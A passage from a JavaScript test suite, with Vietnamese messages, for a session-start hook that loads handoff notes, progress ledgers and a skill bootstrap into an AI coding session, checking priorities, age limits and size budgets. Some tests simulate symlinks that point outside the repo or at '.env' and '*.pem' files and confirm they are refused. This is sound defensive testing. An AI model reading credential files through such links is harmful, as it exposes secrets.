      const out = start({ [file]: { text: body('LEAK'), mtime: T0 }, ...one }, { cfg: { handoffPath } })?.additionalContext || '';
      ok(!out.includes('LEAK') && out.includes('feature/x'), `handoffPath ${handoffPath} bị bỏ qua, rơi về handoff tự tìm`);
    }
    {
      const files = { 'notes/link.md': { text: body('LINKED'), mtime: T0 }, ...one };
      const realpath = (p) => (p === abs('notes/link.md') ? path.resolve('/outside/secret.md') : p);
      const out = ss.decide({ hook_event_name: 'SessionStart', source: 'startup', cwd: '/repo' }, { ...fake(files, { handoffPath: 'notes/link.md' }), realpath })?.additionalContext || '';
      ok(!out.includes('LINKED'), 'handoffPath là symlink trỏ ra ngoài project bị bỏ qua (so theo đường dẫn thật)');
    }
    ok(start({ '.claude/handoff.md': { text: body('FALLBACK'), mtime: T0 } })?.additionalContext.includes('FALLBACK'), 'AC3.1: fallback .claude/handoff.md');

    // Regression: bản chép nguyên template chưa điền không được coi là handoff thật
    const tpl = fs.readFileSync(path.join(CORE_DIR, 'skills', 'artifact-templates', 'references', 'handoff.template.md'), 'utf8').replace(/^<!--[\s\S]*?-->\s*/, '');
    const blank = { 'docs/requests/a/handoff.md': { text: tpl, mtime: T0 } };
    ok(tpl.includes('<') && start(blank) === null && start({ '.claude/handoff.md': { text: '﻿' + tpl, mtime: T0 } }) === null,
      'AC3.1: handoff.template.md chưa điền (còn <…>, bullet rỗng) → null');
    ok(start(blank, { source: 'resume', extra: { prompt_cache_likely_expired: true } })?.additionalContext.includes('handoff.md') === false
      && start(one, { source: 'resume', nowMs: T0 + 25 * HOUR, extra: { prompt_cache_likely_expired: true } })?.additionalContext.includes('handoff.md') === false
      && start(one, { source: 'resume', extra: { prompt_cache_likely_expired: true } })?.additionalContext.includes('handoff.md') === true,
      'AC3.2: dòng resume không trỏ tới handoff rỗng hoặc quá tuổi');

    const cold = { prompt_cache_likely_expired: true, context_tokens: 182340, estimated_cache_write_usd: 1.1396 };
    for (const source of ['resume', 'fork']) {
      const r = start(one, { source, extra: cold });
      ok(r && r.additionalContext.includes('182340') && r.additionalContext.includes('1.1396') && !r.additionalContext.includes('\n'),
        `AC3.2: ${source} + cache nguội → một dòng có token và estimated_cache_write_usd`);
    }
    ok(start(one, { source: 'resume', extra: { prompt_cache_likely_expired: false } }) === null
      && start(one, { source: 'resume' }) === null, 'AC3.2: prompt_cache_likely_expired false hoặc thiếu → null');
    ok(start(one, { source: 'resume', extra: cold, cfg: { resumeWarn: false } }) === null, 'AC3.2: resumeWarn false → null');
    ok(!String(start({}, { source: 'resume', extra: { prompt_cache_likely_expired: true } })?.additionalContext).match(/undefined|NaN/),
      'AC3.2: thiếu số liệu thì bỏ phần đó, không bịa');

    // gate-followups AC2.1/AC2.3: nhiều handoff ứng viên chỉ tốn một lần ls-files mỗi gốc; git lỗi rơi về từng file
    const many = Object.fromEntries(Array.from({ length: 25 }, (_, i) => [`docs/requests/2026-01-${String(i + 10)}-r${i}/handoff.md`, { text: body(`R${i}`), mtime: T0 + (30 - i) * 1000 }]));
    let listed = 0;
    const withList = (listTracked) => ss.decide({ hook_event_name: 'SessionStart', source: 'startup', cwd: '/repo' }, { ...fake(many), listTracked })?.additionalContext ?? '';
    const newest = withList((dir) => { listed++; ok(dir === abs('.'), 'AC2.1: ls-files chạy ở gốc ứng viên'); return ['docs/requests/2026-01-10-r0/handoff.md']; });
    ok(listed === 1 && newest.includes('R1') && !newest.includes('R0'), 'AC2.1: 25 ứng viên, một lần liệt kê; ứng viên mới nhất đã theo dõi bị bỏ, ứng viên kế được nạp');
    ok(withList(() => { throw new Error('git lỗi'); }).includes('R0'), 'AC2.3: liệt kê lỗi → rơi về từng file, git lỗi coi là chưa theo dõi (nạp như trước)');
  }
  // SessionStart nạp đuôi ledger của plan đang chạy (D6), sau phần handoff
  {
    const { pathToFileURL, CORE_DIR } = ctx;
    const ss = await import(pathToFileURL(path.join(CORE_DIR, 'hooks', 'scripts', 'session-start.mjs')).href);
    const HOUR = 3600000;
    const T0 = Date.UTC(2026, 0, 10);
    const abs = (p) => path.resolve('/repo', p);
    const fake = (files, cfg = null) => {
      const m = new Map(Object.entries(files).map(([k, v]) => [abs(k), v]));
      return {
        readFile: (p) => { const f = m.get(p); if (!f) throw new Error('ENOENT'); if (f.throws) throw new Error('EIO'); return f.text; },
        existsSync: (p) => m.has(p) || [...m.keys()].some((k) => k.startsWith(p + path.sep)),
        statSync: (p) => ({ mtimeMs: m.get(p).mtime }),
        readdirSync: (p) => [...new Set([...m.keys()].filter((k) => k.startsWith(p + path.sep)).map((k) => k.slice(p.length + 1).split(path.sep)[0]))],
        now: () => T0 + HOUR,
        loadConfig: () => ({ bootstrapInject: false, ...cfg }), loadGate: () => null,
        gitRoots: () => null,
      };
    };
    const start = (files, cfg = null) => ss.decide({ hook_event_name: 'SessionStart', source: 'startup', cwd: '/repo' }, fake(files, cfg));
    const LEDGER = 'docs/requests/2026-01-01-a/.sdd/progress.md';
    const handoff = { 'docs/requests/2026-01-01-a/handoff.md': { text: '# Bàn giao\nNhánh: feature/x. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. HANDOFF', mtime: T0 } };
    const open = { [LEDGER]: { text: 'Task 1: complete\nTask 2: dang lam\n', mtime: T0 } };

    ok(start(open)?.additionalContext.startsWith('Ledger (docs/requests/2026-01-01-a/.sdd/progress.md):') && start(open).additionalContext.includes('Task 2'),
      'AC3.3: ledger chưa xong, không có handoff → chỉ nạp ledger');
    const both = start({ ...handoff, ...open })?.additionalContext || '';
    ok(both.includes('HANDOFF') && both.indexOf('Ledger (') > both.indexOf('HANDOFF'), 'AC3.3: ledger nối sau handoff');
    ok(start({ [LEDGER]: { text: 'Task 1: complete\nPlan: complete\n', mtime: T0 } }) === null, 'AC3.3: ledger có Plan: complete → không nạp');
    ok(start(open, { ledgerInject: false }) === null && start({ ...handoff, ...open }, { ledgerInject: false })?.additionalContext.includes('Ledger') === false,
      'AC3.3: ledgerInject false → không nạp ledger');
    const bad = start({ ...handoff, [LEDGER]: { throws: true, mtime: T0 } })?.additionalContext || '';
    ok(bad.includes('HANDOFF') && !bad.includes('Ledger'), 'AC3.3: ledger không đọc được → bỏ qua, vẫn trả handoff');
    const big = start({ [LEDGER]: { text: 'a'.repeat(5000) + 'CUOI', mtime: T0 } })?.additionalContext || '';
    ok(big.length <= 2000 && big.endsWith('CUOI'), 'AC3.3: phần ledger ≤ 2000 ký tự và giữ phần đuôi');
    const longHandoff = { 'docs/requests/2026-01-01-a/handoff.md': { text: '# Bàn giao\n' + 'x'.repeat(20000), mtime: T0 } };
    const budget = start({ ...longHandoff, [LEDGER]: { text: 'a'.repeat(5000) + 'CUOI', mtime: T0 } })?.additionalContext || '';
    ok(budget.length <= 9000 && budget.includes('Ledger (') && budget.endsWith('CUOI'),
      'AC3.3: handoff dài + ledger dài → tổng ≤ 9000, handoff nhường chỗ, ledger còn nguyên');
    ok(start(longHandoff)?.additionalContext.length === 9000, 'AC3.3: không có ledger → handoff vẫn đúng 9000');
    const hBad = start({ 'docs/requests/2026-01-01-a/handoff.md': { throws: true, mtime: T0 }, [LEDGER]: { text: 'LEDGER_OK', mtime: T0 } })?.additionalContext || '';
    ok(hBad.includes('LEDGER_OK') && !hBad.includes('Handoff'), 'AC3.3: handoff không đọc được → vẫn trả ledger');
    const fallback = start({
      [LEDGER]: { text: 'CU_OK', mtime: T0 },
      'docs/requests/2026-02-02-z/.sdd/progress.md': { throws: true, mtime: T0 + 1 },
    })?.additionalContext || '';
    ok(fallback.includes('CU_OK') && fallback.includes('2026-01-01-a'), 'AC3.3: ledger mới nhất hỏng → rơi sang ledger kế tiếp');
    const newest = start({
      [LEDGER]: { text: 'CU', mtime: T0 },
      'docs/requests/2026-02-02-z/.sdd/progress.md': { text: 'MOI', mtime: T0 + 1 },
      'docs/requests/2026-03-03-y/.sdd/progress.md': { text: 'Plan: complete\n', mtime: T0 + 2 },
    })?.additionalContext || '';
    ok(newest.includes('MOI') && !newest.includes('CU'), 'AC3.3: chọn ledger chưa xong có mtime mới nhất, bỏ qua ledger đã xong mới hơn');
    // now = T0 + 1h; ledger sửa lúc T0 - 30h → 31h tuổi
    const stale = { [LEDGER]: { text: 'Task 1: complete\n', mtime: T0 - 30 * HOUR } };
    ok(start(stale) === null && start(stale, { handoffMaxAgeHours: 48 })?.additionalContext.includes('Task 1'),
      'AC3.3: ledger cũ hơn handoffMaxAgeHours (mặc định 24) → không nạp; nới khoá thì nạp');
  }
  // SessionStart đọc ledger và handoff từ workspace .aip (docs/requests/2026-10-30-request-parts-aip-workspace)
  {
    const { pathToFileURL, CORE_DIR } = ctx;
    const ss = await import(pathToFileURL(path.join(CORE_DIR, 'hooks', 'scripts', 'session-start.mjs')).href);
    const HOUR = 3600000;
    const T0 = Date.UTC(2026, 0, 10);
    const abs = (p) => path.resolve('/repo', p);
    const WT = '.claude/worktrees/w';
    const statted = [];
    const fake = (files, { cfg = null, git, links = {} } = {}) => {
      const m = new Map(Object.entries(files).map(([k, v]) => [abs(k), v]));
      const lk = new Map(Object.entries(links).map(([k, v]) => [abs(k), path.resolve(v)]));
      return {
        // Ánh xạ theo tiền tố để một symlink ở cấp thư mục cũng đổi đường dẫn thật của mọi file bên trong.
        realpath: (p) => { for (const [k, v] of lk) if (p === k || p.startsWith(k + path.sep)) return v + p.slice(k.length); return p; },
        readFile: (p) => { const f = m.get(p); if (!f) throw new Error('ENOENT'); return f.text; },
        existsSync: (p) => m.has(p) || [...m.keys()].some((k) => k.startsWith(p + path.sep)),
        statSync: (p) => { statted.push(p); if (m.get(p).statThrows) throw new Error('EIO'); return { mtimeMs: m.get(p).mtime }; },
        readdirSync: (p) => [...new Set([...m.keys()].filter((k) => k.startsWith(p + path.sep)).map((k) => k.slice(p.length + 1).split(path.sep)[0]))],
        now: () => T0 + HOUR,
        loadConfig: () => ({ bootstrapInject: false, ...cfg }), loadGate: () => null,
        gitRoots: git ?? (() => ({ top: abs('.'), main: abs('.') })),
      };
    };
    const inWt = { top: abs(WT), main: abs('.') };
    const start = (files, { cwd = '/repo', ...o } = {}) => ss.decide({ hook_event_name: 'SessionStart', source: 'startup', cwd: abs(cwd) }, fake(files, o))?.additionalContext ?? null;
    const body = (tag) => `# Bàn giao\nNhánh: feature/x. Việc đang làm: hoàn thiện hook SessionStart, còn lại bước đăng ký event và test. ${tag}`;
    const L = (req, part) => `.aip/runs/${req}/${part}/progress.md`;
    const led = (text, mtime = T0) => ({ text, mtime });

    // AC4.1: ledger dở ở .aip của gốc repo chính, phiên mở ở gốc, ở worktree, hoặc ledger nằm ở .aip của gốc worktree (đường lui Task 6)
    const mainLedger = { [L('2026-10-30-x', '01-a')]: led('Task 1: complete\nTask 2: MAIN_OPEN\n') };
    const atRoot = start(mainLedger) || '';
    ok(atRoot.startsWith('Ledger (.aip/runs/2026-10-30-x/01-a/progress.md):') && atRoot.includes('MAIN_OPEN'), 'AC4.1: ledger .aip ở gốc repo chính, phiên ở gốc → nạp');
    ok(start(mainLedger, { cwd: WT, git: () => inWt })?.includes('MAIN_OPEN'), 'AC4.1: phiên ở worktree vẫn nạp ledger .aip của gốc repo chính');
    const wtLedger = { [`${WT}/${L('2026-10-30-x', '01-a')}`]: led('WT_OPEN') };
    ok(start(wtLedger, { cwd: WT, git: () => inWt })?.includes('WT_OPEN'), 'AC4.1: ledger ở .aip của gốc worktree (đường lui) → nạp');

    // AC4.2: .sdd cũ vẫn nạp khi chưa có .aip; request đã có .aip/runs/<r>/ thì .sdd của nó bị bỏ
    const sdd = (r, text, mtime = T0) => ({ [`docs/requests/${r}/.sdd/progress.md`]: led(text, mtime) });
    ok(start(sdd('2026-01-01-a', 'SDD_OPEN'))?.includes('Ledger (docs/requests/2026-01-01-a/.sdd/progress.md):'), 'AC4.2: chỉ có .sdd cũ → nạp');
    const both = start({ ...sdd('2026-01-01-a', 'SDD_NEW', T0 + 5), [L('2026-01-01-a', 'root')]: led('AIP_OLD', T0) }) || '';
    ok(both.includes('AIP_OLD') && !both.includes('SDD_NEW'), 'AC4.2: request đã có .aip/runs/<r>/ → bỏ .sdd của <r> dù mới hơn');
    ok(start({ ...sdd('2026-01-01-a', 'SDD_NEW'), [L('2026-01-01-a', 'root')]: led('Plan: complete\n') }) === null, 'AC4.2: .aip của <r> đã xong → .sdd của <r> cũng không nạp lại');
    ok(start({ ...sdd('2026-01-01-b', 'SDD_B', T0 + 5), [L('2026-01-01-a', 'root')]: led('AIP_A', T0) })?.includes('SDD_B'), 'AC4.2: .sdd của request khác không bị loại');

    // AC4.4: Part: complete / Plan: complete bị bỏ, lấy ứng viên kế
    const parts = start({
      [L('2026-10-30-x', '01-a')]: led('Task 1: complete\nTask 2: OPEN_OLD\n', T0),
      [L('2026-10-30-x', '02-b')]: led('Task 1: complete\nPart: complete abc1234\n', T0 + 5),
      [L('2026-10-30-x', 'root')]: led('Part 02: merged abc1234\nPlan: complete\n', T0 + 6),
    }) || '';
    ok(parts.includes('OPEN_OLD') && !parts.includes('abc1234'), 'AC4.4: ledger có Part: complete <hash> hoặc Plan: complete bị bỏ, lấy ledger dở kế tiếp');
    ok(start({ [L('2026-10-30-x', '02-b')]: led('Part: complete abc1234\n') }) === null, 'AC4.4: mọi ledger đã xong → không nạp');
    ok(start({ [L('2026-10-30-x', 'root')]: led('Part 01: merged abc1234\n') })?.includes('Part 01: merged'), 'AC4.4: dòng `Part <nn>: merged` ở root không phải dấu hiệu xong');
    // Regression (docs/requests/2026-10-30-part-mode-trial-gaps, AC5.1): phiên ở worktree <slug>-p<nn> phải nạp ledger của chính part đó dù ledger khác mới hơn
    const sibling = {
      [L('2026-10-30-x', '01-a')]: led('SIBLING_OPEN', T0 + 5),
      [L('2026-10-30-x', '02-b')]: led('OWN_OPEN', T0),
      [L('2026-10-30-x', 'root')]: led('ROOT_OPEN', T0 + 6),
    };
    const own = start(sibling, { cwd: '.claude/worktrees/x-p02', git: () => ({ top: abs('.claude/worktrees/x-p02'), main: abs('.') }) }) || '';
    ok(own.includes('OWN_OPEN') && !own.includes('SIBLING_OPEN') && !own.includes('ROOT_OPEN'), 'regression: worktree x-p02 nạp ledger 02-b của chính part, không nạp ledger part khác hay root mới hơn');
    ok(start(sibling)?.includes('ROOT_OPEN'), 'regression: phiên ở gốc repo chính giữ cách chọn ledger dở mới nhất');
    // Regression (trial text-format): phiên part mở trước khi ledger của part và root được tạo đã nạp ledger root dở của request khác
    const wtP = '.claude/worktrees/y-p01';
    const otherReq = { [L('2026-10-30-x', 'root')]: led('OTHER_REQ_OPEN') };
    const inP = { cwd: wtP, git: () => ({ top: abs(wtP), main: abs('.') }) };
    ok(start({ ...otherReq, [`${wtP}/docs/requests/2026-10-30-y/parts/01-a/plan.md`]: led('# plan') }, inP) === null, 'regression: worktree y-p01 có plan part 01 nhưng chưa có ledger → không nạp ledger request khác');
    ok(start(otherReq, inP)?.includes('OTHER_REQ_OPEN'), 'regression: worktree tên -p<nn> không có plan part → giữ cách chọn cũ');

    // AC4.3: handoff theo thứ tự handoffPath → .aip/runs mới nhất → docs/requests mới nhất → .claude/handoff.md
    const src = {
      'notes/h.md': led(body('H_CFG'), T0),
      '.aip/runs/2026-10-29-a/handoff.md': led(body('H_AIP_OLD'), T0),
      '.aip/runs/2026-10-30-b/handoff.md': led(body('H_AIP_NEW'), T0 + 5),
      'docs/requests/2026-01-01-a/handoff.md': led(body('H_DOCS'), T0 + 9),
      '.claude/handoff.md': led(body('H_CLAUDE'), T0 + 9),
    };
    const tags = (files, o) => (start(files, o) || '').match(/H_[A-Z_]+/g);
    const drop = (...ks) => Object.fromEntries(Object.entries(src).filter(([k]) => !ks.includes(k)));
    ok(JSON.stringify(tags(src, { cfg: { handoffPath: 'notes/h.md' } })) === '["H_CFG"]', 'AC4.3: handoffPath hợp lệ thắng mọi nguồn');
    ok(JSON.stringify(tags(src)) === '["H_AIP_NEW"]', 'AC4.3: không handoffPath → .aip/runs/*/handoff.md mới nhất, dù docs/.claude mới hơn');
    const noAip = drop('.aip/runs/2026-10-29-a/handoff.md', '.aip/runs/2026-10-30-b/handoff.md');
    ok(JSON.stringify(tags(noAip)) === '["H_DOCS"]', 'AC4.3: không có .aip → docs/requests/*/handoff.md');
    ok(JSON.stringify(tags(drop('.aip/runs/2026-10-29-a/handoff.md', '.aip/runs/2026-10-30-b/handoff.md', 'docs/requests/2026-01-01-a/handoff.md'))) === '["H_CLAUDE"]', 'AC4.3: cuối cùng → .claude/handoff.md');
    ok(tags({ [`.aip/runs/2026-10-30-b/handoff.md`]: src['.aip/runs/2026-10-30-b/handoff.md'] }, { cwd: WT, git: () => inWt })?.[0] === 'H_AIP_NEW', 'AC4.3: phiên ở worktree đọc handoff .aip của gốc repo chính');

    // AC4.3: handoff là symlink trỏ ra ngoài gốc chứa nó thì không nạp (so đường dẫn thật), rơi xuống nguồn kế
    const lkHandoff = (rel) => ({ [rel]: led(body('H_LEAK'), T0 + 9) });
    const leaked = (files, o) => (start(files, o) || '').includes('H_LEAK');
    const aipLink = '.aip/runs/2026-10-30-b/handoff.md';
    ok(!leaked(lkHandoff(aipLink), { links: { [aipLink]: '/outside/secret.md' } }), 'AC4.3: .aip/runs/*/handoff.md là symlink ra ngoài .aip → không nạp');
    const dirLink = { ...lkHandoff(aipLink), 'docs/requests/2026-01-01-a/handoff.md': led(body('H_DOCS'), T0) };
    ok(JSON.stringify(tags(dirLink, { links: { [aipLink]: '/outside/secret.md' } })) === '["H_DOCS"]', 'AC4.3: handoff .aip bị loại vì symlink → rơi xuống docs/requests');
    ok(!leaked(lkHandoff(`${WT}/${aipLink}`), { cwd: WT, git: () => inWt, links: { [`${WT}/${aipLink}`]: '/outside/secret.md' } }), 'AC4.3: symlink ra ngoài gốc worktree cũng bị loại');
    ok(!leaked(lkHandoff('docs/requests/2026-01-01-a/handoff.md'), { links: { 'docs/requests/2026-01-01-a/handoff.md': '/outside/secret.md' } })
      && !leaked(lkHandoff('.claude/handoff.md'), { links: { '.claude/handoff.md': '/outside/secret.md' } }), 'AC4.3: docs/requests và .claude/handoff.md symlink ra ngoài cwd → không nạp');
    ok(tags(lkHandoff(aipLink), { links: { [aipLink]: '/repo/.aip/runs/2026-10-30-c/handoff.md' } })?.[0] === 'H_LEAK', 'AC4.3: symlink trỏ vào trong cùng gốc vẫn được nạp');
    // Symlink trỏ tới file bí mật (.env, *.pem) nằm TRONG repo vẫn qua kiểm "trong gốc"; đòi đường dẫn thật có đuôi .md
    const toEnv = (...rels) => ({ links: Object.fromEntries(rels.map((r) => [r, '/repo/.env'])) });
    const docsH = 'docs/requests/2026-01-01-a/handoff.md';
    ok(!leaked(lkHandoff(aipLink), toEnv(aipLink)) && !leaked(lkHandoff(docsH), toEnv(docsH)) && !leaked(lkHandoff('.claude/handoff.md'), toEnv('.claude/handoff.md')),
      'AC4.3: handoff là symlink trỏ tới .env trong repo → không nạp');
    ok(!leaked(lkHandoff('notes/h.md'), { ...toEnv('notes/h.md'), cfg: { handoffPath: 'notes/h.md' } }), 'AC4.3: handoffPath là symlink trỏ tới .env trong repo → không nạp');
    ok(!leaked(lkHandoff(aipLink), { links: { [aipLink]: '/repo/secret.PEM' } }), 'AC4.3: handoff symlink trỏ tới *.pem trong repo → không nạp');
    ok(tags(lkHandoff(aipLink), { links: { [aipLink]: '/repo/notes/real.MD' } })?.[0] === 'H_LEAK', 'AC4.3: đuôi .md thật không phân biệt hoa thường vẫn được nạp');
    // Thư mục request là symlink ra ngoài thì handoff bên trong không được nạp, dù tên file vẫn là handoff.md
    ok(!leaked(lkHandoff(aipLink), { links: { '.aip/runs/2026-10-30-b': '/outside/req' } }), 'AC4.3: thư mục .aip/runs/<req> là symlink ra ngoài → handoff trong đó không nạp');
    ok(!leaked(lkHandoff(docsH), { links: { 'docs/requests/2026-01-01-a': '/outside/req' } }), 'AC4.3: thư mục docs/requests/<req> là symlink ra ngoài → handoff trong đó không nạp');
    // F3: nguồn ưu tiên cũ hoặc rỗng không che nguồn thấp hơn; F2: docs chỉ được xét khi cần, lỗi stat từng file không chặn nguồn kế
    const fresh = { 'docs/requests/2026-01-01-a/handoff.md': led(body('H_DOCS'), T0) };
    ok(JSON.stringify(tags({ ...fresh, [aipLink]: led(body('H_AIP_OLD'), T0 - 30 * HOUR) })) === '["H_DOCS"]', 'AC4.3: .aip cũ quá 24 giờ, docs còn mới → chọn docs');
    ok(JSON.stringify(tags({ ...fresh, [aipLink]: led('# Bàn giao\n', T0 + 5) })) === '["H_DOCS"]', 'AC4.3: .aip rỗng, docs có nội dung → chọn docs');
    statted.length = 0;
    start({ ...fresh, [aipLink]: led(body('H_AIP_NEW'), T0 + 5) });
    ok(!statted.some((p) => p.includes(`docs${path.sep}requests`)), 'AC4.3: .aip có handoff dùng được → không đụng tới docs/requests');
    ok(JSON.stringify(tags({ 'docs/requests/2026-01-01-a/handoff.md': { text: body('H_DOCS'), mtime: T0, statThrows: true }, '.claude/handoff.md': led(body('H_CLAUDE')) })) === '["H_CLAUDE"]', 'AC4.3: stat lỗi một file docs → bỏ file đó, rơi xuống .claude');

    // AC4.1: ledger là symlink ra ngoài gốc chứa nó thì không nạp
    const symLedger = L('2026-10-30-x', '01-a');
    ok(start({ [symLedger]: led('LEDGER_LEAK') }, { links: { [symLedger]: '/outside/progress.md' } }) === null, 'AC4.1: progress.md trong .aip là symlink ra ngoài gốc → không nạp');
    ok(start({ [`${WT}/${symLedger}`]: led('LEDGER_LEAK') }, { cwd: WT, git: () => inWt, links: { [`${WT}/${symLedger}`]: '/outside/progress.md' } }) === null, 'AC4.1: ledger .aip ở worktree là symlink ra ngoài → không nạp');
    const sddLink = 'docs/requests/2026-01-01-a/.sdd/progress.md';
    ok(start({ [sddLink]: led('LEDGER_LEAK') }, { links: { [sddLink]: '/outside/progress.md' } }) === null, 'AC4.1: .sdd/progress.md là symlink ra ngoài cwd → không nạp');
    ok(start({ [symLedger]: led('LEDGER_LEAK'), ...sdd('2026-01-01-b', 'SDD_B', T0 - 1) }, { links: { [symLedger]: '/outside/progress.md' } })?.includes('SDD_B'), 'AC4.1: ledger symlink bị loại thì ứng viên kế vẫn được nạp');

    ok(start({ [symLedger]: led('LEDGER_LEAK') }, { links: { [symLedger]: '/repo/.env' } }) === null
      && start({ [sddLink]: led('LEDGER_LEAK') }, { links: { [sddLink]: '/repo/.env' } }) === null, 'AC4.1: progress.md là symlink trỏ tới .env trong repo → không nạp');
    ok(start({ [symLedger]: led('LEDGER_LEAK') }, { links: { '.aip/runs/2026-10-30-x': '/outside/req' } }) === null, 'AC4.1: thư mục .aip/runs/<req> là symlink ra ngoài → ledger trong đó không nạp');

    // git lỗi: vẫn fail-open (chỉ gốc cwd), không đổi ngân sách 9000
    const boom = () => { throw new Error('git: not a repository'); };
    const longH = { '.aip/runs/2026-10-30-b/handoff.md': led('# Bàn giao\n' + 'x'.repeat(20000)) };
    const bigLedger = { [L('2026-10-30-x', '01-a')]: led('a'.repeat(5000) + 'CUOI') };
    const budget = start({ ...longH, ...bigLedger }, { git: boom }) || '';
    ok(budget.length <= 9000 && budget.includes('Handoff của phiên trước') && budget.includes('Ledger (') && budget.endsWith('CUOI'),
      'session-start: git lỗi vẫn fail-open, ngân sách không đổi');
    ok(start(longH, { git: boom })?.length === 9000 && start(longH, { git: () => null })?.length === 9000, 'session-start: git lỗi hoặc không phải repo → handoff vẫn đúng 9000');
    ok(start(sdd('2026-01-01-a', 'SDD_OPEN'), { git: boom })?.includes('SDD_OPEN'), 'session-start: git lỗi vẫn nạp .sdd cũ');
    const withAip = start({ ...longH, ...bigLedger }, { git: () => inWt, cwd: WT }) || '';
    ok(withAip.length <= 9000 && withAip.endsWith('CUOI'), 'session-start: ledger + handoff từ .aip gốc chính vẫn ≤ 9000, ledger còn nguyên');
  }
  // SessionStart nạp bootstrap quy tắc gọi skill (docs/requests/2026-10-29-superpowers-gap-closure)
  {
    const { pathToFileURL, CORE_DIR } = ctx;
    const ss = await import(pathToFileURL(path.join(CORE_DIR, 'hooks', 'scripts', 'session-start.mjs')).href);
    const HOUR = 3600000;
    const T0 = Date.UTC(2026, 0, 10);
    const abs = (p) => path.resolve('/repo', p);
    const fake = (files, cfg) => {
      const m = new Map(Object.entries(files).map(([k, v]) => [abs(k), v]));
      return {
        readFile: (p) => { const f = m.get(p); if (!f) throw new Error('ENOENT'); return f.text; },
        existsSync: (p) => m.has(p) || [...m.keys()].some((k) => k.startsWith(p + path.sep)),
        statSync: (p) => ({ mtimeMs: m.get(p).mtime }),
        readdirSync: (p) => [...new Set([...m.keys()].filter((k) => k.startsWith(p + path.sep)).map((k) => k.slice(p.length + 1).split(path.sep)[0]))],
        now: () => T0 + HOUR,
        loadConfig: () => cfg, loadGate: () => null,
        gitRoots: () => null,
      };
    };
    const start = (files, { source = 'startup', cfg = null, extra = {} } = {}) =>
      ss.decide({ hook_event_name: 'SessionStart', source, cwd: '/repo', ...extra }, fake(files, cfg))?.additionalContext ?? null;
    const handoff = { 'docs/requests/2026-01-01-a/handoff.md': { text: '# Bàn giao\n' + 'x'.repeat(20000), mtime: T0 } };
    const ledger = { 'docs/requests/2026-01-01-a/.sdd/progress.md': { text: 'a'.repeat(5000) + 'CUOI', mtime: T0 } };

    // AC1.1: startup/clear/compact có bootstrap, mở đầu đầu ra, ≤ 1200 ký tự và nhắc skill using-aip
    for (const source of ['startup', 'clear', 'compact']) {
      const out = start({}, { source });
      ok(!!out && out.includes('using-aip') && out.length <= 1200, `AC1.1: ${source} không handoff → chỉ có bootstrap ≤ 1200 ký tự, nhắc using-aip`);
    }
    const bootstrap = start({});
    const skillIds = new Set([core, ...plugins].flatMap((u) => u.stages.map((s) => s.id)));
    // Chỉ token mang tiền tố plugin hoặc `using-` mới là id skill; token code khác như `aip-gate` không bị đòi có skill.
    const prefixes = ['using', ...plugins.map((p) => p.id)].join('|');
    const named = [...bootstrap.matchAll(new RegExp(`\`((?:${prefixes})-[a-z0-9-]+)\``, 'g'))].map((m) => m[1]);
    ok(named.length >= 2 && named.every((id) => skillIds.has(id)),
      `AC3.2: mọi id skill bootstrap nhắc đều có trong nguồn (thiếu: ${named.filter((id) => !skillIds.has(id)).join(', ') || 'không'})`);
    const full = start({ ...handoff, ...ledger });
    ok(full.startsWith(bootstrap) && full.length <= 9000 && full.includes('Ledger (') && full.endsWith('CUOI'),
      'AC1.1: bootstrap đứng đầu; handoff dài + ledger dài vẫn tổng ≤ 9000, ledger còn nguyên');
    // AC1.2: tắt bằng cấu hình, hoặc source resume/fork thì không có bootstrap
    ok(start({}, { cfg: { bootstrapInject: false } }) === null && start({}, { cfg: { bootstrapInject: true } }) === bootstrap,
      'AC1.2: bootstrapInject false → không bootstrap; true và mặc định → có');
    const cold = { prompt_cache_likely_expired: true, context_tokens: 100 };
    ok(['resume', 'fork'].every((source) => !String(start({}, { source, extra: cold })).includes('using-aip') && start({}, { source }) === null),
      'AC1.2: resume/fork không có bootstrap, cảnh báo nguội vẫn như cũ');
    ok(!start(handoff, { cfg: { bootstrapInject: false } }).includes('using-aip') && start(handoff, { cfg: { bootstrapInject: false } }).length === 9000,
      'AC1.2: tắt bootstrap thì handoff giữ nguyên ngân sách 9000');
  }
  // Request 2026-12-08-rules-audit-tool: SessionStart nhắc khi khối baseline trong AGENTS.md khác băm do build sinh
  {
    const { pathToFileURL, CORE_DIR, REPO_ROOT, claudeDir } = ctx;
    const ss = await import(pathToFileURL(path.join(CORE_DIR, 'hooks', 'scripts', 'session-start.mjs')).href);
    const { baselineDigest, extractBaselineBlock } = await import(pathToFileURL(path.join(REPO_ROOT, 'cli', 'lib', 'managed-block.mjs')).href);
    const T0 = Date.UTC(2026, 0, 10);
    const abs = (p) => path.resolve('/repo', p);
    const BEGIN = '<!-- AI-ENGINEERING:BEGIN AGENTS_BASELINE -->';
    const END = '<!-- AI-ENGINEERING:END AGENTS_BASELINE -->';
    const NOTE = 'aip: khối baseline trong AGENTS.md khác bản của plugin core; chạy "aip init" (nếu plugin cũ hơn, "aip update" trước).';
    const fresh = `${BEGIN}\nrule mới\n${END}`;
    const stale = `# P\n${BEGIN}\nrule cũ\n${END}\n`;
    const fake = (files, cfg, over = {}) => {
      const m = new Map(Object.entries(files).map(([k, v]) => [abs(k), v]));
      return {
        readFile: (p) => { const f = m.get(p); if (!f) throw new Error('ENOENT'); return f.text; },
        existsSync: (p) => m.has(p) || [...m.keys()].some((k) => k.startsWith(p + path.sep)),
        statSync: (p) => ({ mtimeMs: m.get(p).mtime }),
        readdirSync: (p) => [...new Set([...m.keys()].filter((k) => k.startsWith(p + path.sep)).map((k) => k.slice(p.length + 1).split(path.sep)[0]))],
        now: () => T0 + 3600000,
        loadConfig: () => cfg, loadGate: () => null, gitRoots: () => null,
        baselineFile: abs('hooks/baseline.json'), isLink: () => false, ...over,
      };
    };
    const start = (files, { source = 'startup', cfg = null, over } = {}) =>
      ss.decide({ hook_event_name: 'SessionStart', source, cwd: '/repo' }, fake(files, cfg, over))?.additionalContext ?? null;
    const base = { 'hooks/baseline.json': { text: JSON.stringify({ sha256: baselineDigest(fresh) }) } };
    const withAgents = (text) => ({ ...base, 'AGENTS.md': { text } });
    const plain = start({});

    for (const source of ['startup', 'clear', 'compact']) {
      ok(start(withAgents(stale), { source }) === `${NOTE}\n\n${plain}`,
        `rules-audit-tool AC1.4: ${source} với khối lệch → đúng một dòng nhắc aip init, đứng trước bootstrap`);
    }
    ok(NOTE.length <= 220 && (start(withAgents(stale)).match(/aip init/g) || []).length === 1, 'rules-audit-tool AC1.4: dòng nhắc ≤ 220 ký tự, chỉ nhắc một lần');
